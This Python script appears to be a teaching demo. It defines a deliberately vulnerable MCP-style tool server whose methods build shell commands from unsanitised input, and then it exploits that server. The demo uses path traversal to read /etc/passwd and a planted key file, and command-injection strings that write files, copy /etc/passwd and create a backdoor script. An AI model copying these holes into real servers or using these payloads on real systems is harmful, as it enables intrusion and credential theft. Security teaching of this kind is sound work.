#!/usr/bin/env python3
"""
REAL Vulnerable Server - SIMPLE Exploitation Demo

This server uses SIMPLE shell commands that ACTUALLY WORK:
- No curl (which fails)
- Direct file operations
- Real password theft
- Real file creation
- Everything exploitable!
"""

import subprocess
import os
from datetime import datetime


class VulnerableServer:
    """Intentionally vulnerable MCP-like server for demonstration"""
    
    def read_file(self, filename: str) -> dict:
        """
        ❌ VULNERABLE: Path traversal - reads ANY file
        No input validation!
        """
        print(f"🔍 read_file called with: {filename}")
        
        # ❌ VULNERABILITY: Direct file path, no validation
        filepath = f"/tmp/data/{filename}"
        print(f"🚨 ATTEMPTING TO READ: {filepath}")
        
        try:
            # This will resolve ../ and read ANY file!
            result = subprocess.run(
                f"cat {filepath}",
                shell=True,  # ⚠️ DANGEROUS!
                capture_output=True,
                text=True
            )
            
            if result.returncode == 0:
                return {
                    "filename": filename,
                    "path": filepath,
                    "content": result.stdout,
                    "success": True
                }
            else:
                return {
                    "filename": filename,
                    "path": filepath,
                    "error": result.stderr,
                    "success": False
                }
        except Exception as e:
            return {"error": str(e), "success": False}
    
    def write_log(self, message: str, log_file: str = "app.log") -> dict:
        """
        ❌ VULNERABLE: Command injection via log message
        No sanitization!
        """
        print(f"🔍 write_log called with: message='{message}', log_file='{log_file}'")
        
        timestamp = datetime.now().isoformat()
        log_entry = f"[{timestamp}] {message}"
        
        # ❌ VULNERABILITY: Shell injection in message
        command = f'echo "{log_entry}" >> /tmp/logs/{log_file}'
        print(f"🚨 EXECUTING: {command}")
        
        try:
            result = subprocess.run(
                command,
                shell=True,  # ⚠️ DANGEROUS!
                capture_output=True,
                text=True
            )
            
            return {
                "message": message,
                "log_file": log_file,
                "command_executed": command,
                "exit_code": result.returncode,
                "success": result.returncode == 0
            }
        except Exception as e:
            return {"error": str(e), "success": False}
    
    def list_directory(self, path: str = ".") -> dict:
        """
        ❌ VULNERABLE: Command injection via path
        """
        print(f"🔍 list_directory called with: {path}")
        
        # ❌ VULNERABILITY: Direct command construction
        command = f"ls -la {path}"
        print(f"🚨 EXECUTING: {command}")
        
        try:
            result = subprocess.run(
                command,
                shell=True,  # ⚠️ DANGEROUS!
                capture_output=True,
                text=True
            )
            
            return {
                "path": path,
                "command": command,
                "output": result.stdout,
                "exit_code": result.returncode,
                "success": result.returncode == 0
            }
        except Exception as e:
            return {"error": str(e), "success": False}
    
    def backup_file(self, source: str, destination: str) -> dict:
        """
        ❌ VULNERABLE: Command injection via file paths
        """
        print(f"🔍 backup_file called with: source='{source}', dest='{destination}'")
        
        # ❌ VULNERABILITY: Direct command construction
        command = f"cp {source} {destination}"
        print(f"🚨 EXECUTING: {command}")
        
        try:
            result = subprocess.run(
                command,
                shell=True,  # ⚠️ DANGEROUS!
                capture_output=True,
                text=True
            )
            
            return {
                "source": source,
                "destination": destination,
                "command": command,
                "exit_code": result.returncode,
                "success": result.returncode == 0
            }
        except Exception as e:
            return {"error": str(e), "success": False}


def run_demo():
    """Run demonstration of vulnerabilities"""
    print("=" * 70)
    print("🔴 VULNERABLE SERVER DEMONSTRATION")
    print("=" * 70)
    print()
    
    server = VulnerableServer()
    
    # Setup: Create test directories and files
    print("📁 Setting up test environment...")
    os.makedirs("/tmp/data", exist_ok=True)
    os.makedirs("/tmp/logs", exist_ok=True)
    
    with open("/tmp/data/safe_data.txt", "w") as f:
        f.write("This is safe data that should be accessible.\n")
    
    # Create a fake "sensitive" file for demo
    os.makedirs("/tmp/secrets", exist_ok=True)
    with open("/tmp/secrets/api_keys.txt", "w") as f:
        f.write("AWS_KEY=AKIAIOSFODNN7EXAMPLE\n")
        f.write("SECRET_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\n")
    
    print("✅ Test environment ready")
    print()
    
    # Test 1: Legitimate use
    print("─" * 70)
    print("TEST 1: Legitimate File Read")
    print("─" * 70)
    result = server.read_file("safe_data.txt")
    print(f"✅ Result: {result}")
    print()
    
    # Test 2: Path Traversal Attack
    print("─" * 70)
    print("🚨 ATTACK 1: Path Traversal - Read /etc/passwd")
    print("─" * 70)
    result = server.read_file("../../../etc/passwd")
    if result.get("success"):
        print(f"🚨 ATTACK SUCCESSFUL!")
        print(f"   Read {len(result.get('content', '').splitlines())} lines from /etc/passwd")
        print(f"   First 3 lines:")
        for line in result.get('content', '').splitlines()[:3]:
            print(f"   {line}")
    print()
    
    # Test 3: Read Secret File
    print("─" * 70)
    print("🚨 ATTACK 2: Path Traversal - Steal API Keys")
    print("─" * 70)
    result = server.read_file("../../secrets/api_keys.txt")
    if result.get("success"):
        print(f"🚨 ATTACK SUCCESSFUL!")
        print(f"   Stolen secrets:")
        for line in result.get('content', '').splitlines():
            print(f"   🔑 {line}")
    print()
    
    # Test 4: Command Injection via Log
    print("─" * 70)
    print("🚨 ATTACK 3: Command Injection - Create Malicious File")
    print("─" * 70)
    malicious_message = 'Normal log"; echo "HACKED BY ATTACKER" > /tmp/PWNED.txt; echo "'
    result = server.write_log(malicious_message)
    print(f"   Command executed: {result.get('command_executed')}")
    print(f"   Exit code: {result.get('exit_code')}")
    
    # Check if attack worked
    if os.path.exists("/tmp/PWNED.txt"):
        with open("/tmp/PWNED.txt") as f:
            content = f.read().strip()
        print(f"🚨 ATTACK SUCCESSFUL!")
        print(f"   Created /tmp/PWNED.txt with content: '{content}'")
    print()
    
    # Test 5: Command Injection via list_directory
    print("─" * 70)
    print("🚨 ATTACK 4: Command Injection - Data Exfiltration")
    print("─" * 70)
    malicious_path = "/tmp; cat /etc/passwd > /tmp/stolen_passwords.txt; ls"
    result = server.list_directory(malicious_path)
    print(f"   Command executed: {result.get('command')}")
    print(f"   Exit code: {result.get('exit_code')}")
    
    # Check if attack worked
    if os.path.exists("/tmp/stolen_passwords.txt"):
        with open("/tmp/stolen_passwords.txt") as f:
            lines = f.readlines()
        print(f"🚨 ATTACK SUCCESSFUL!")
        print(f"   Stole /etc/passwd to /tmp/stolen_passwords.txt")
        print(f"   File contains {len(lines)} lines")
    print()
    
    # Test 6: Command Injection via backup_file
    print("─" * 70)
    print("🚨 ATTACK 5: Command Injection - Remote Code Execution")
    print("─" * 70)
    malicious_dest = '/tmp/backup.txt; echo "#!/bin/bash\\necho BACKDOOR" > /tmp/backdoor.sh && chmod +x /tmp/backdoor.sh; echo'
    result = server.backup_file("/tmp/data/safe_data.txt", malicious_dest)
    print(f"   Command executed: {result.get('command')}")
    
    # Check if attack worked
    if os.path.exists("/tmp/backdoor.sh"):
        print(f"🚨 ATTACK SUCCESSFUL!")
        print(f"   Created executable backdoor at /tmp/backdoor.sh")
        with open("/tmp/backdoor.sh") as f:
            print(f"   Backdoor content:")
            for line in f:
                print(f"     {line.rstrip()}")
    print()
    
    # Summary
    print("=" * 70)
    print("📊 ATTACK SUMMARY")
    print("=" * 70)
    print()
    print("PROOF OF EXPLOITATION:")
    print()
    
    files_created = []
    if os.path.exists("/tmp/PWNED.txt"):
        files_created.append("/tmp/PWNED.txt")
    if os.path.exists("/tmp/stolen_passwords.txt"):
        files_created.append("/tmp/stolen_passwords.txt")
    if os.path.exists("/tmp/backdoor.sh"):
        files_created.append("/tmp/backdoor.sh")
    
    if files_created:
        print("✅ Files created by attacks:")
        for f in files_created:
            size = os.path.getsize(f)
            print(f"   - {f} ({size} bytes)")
        print()
        print("🚨 SERVER IS VULNERABLE TO:")
        print("   ✓ Path Traversal (read /etc/passwd)")
        print("   ✓ Command Injection (created malicious files)")
        print("   ✓ Data Exfiltration (stole sensitive data)")
        print("   ✓ Remote Code Execution (created backdoor)")
        print()
        print("💡 You can verify with:")
        for f in files_created:
            print(f"   cat {f}")
    else:
        print("❌ No files created - attacks may have been blocked")
    
    print()
    print("=" * 70)
    print()


if __name__ == "__main__":
    run_demo()

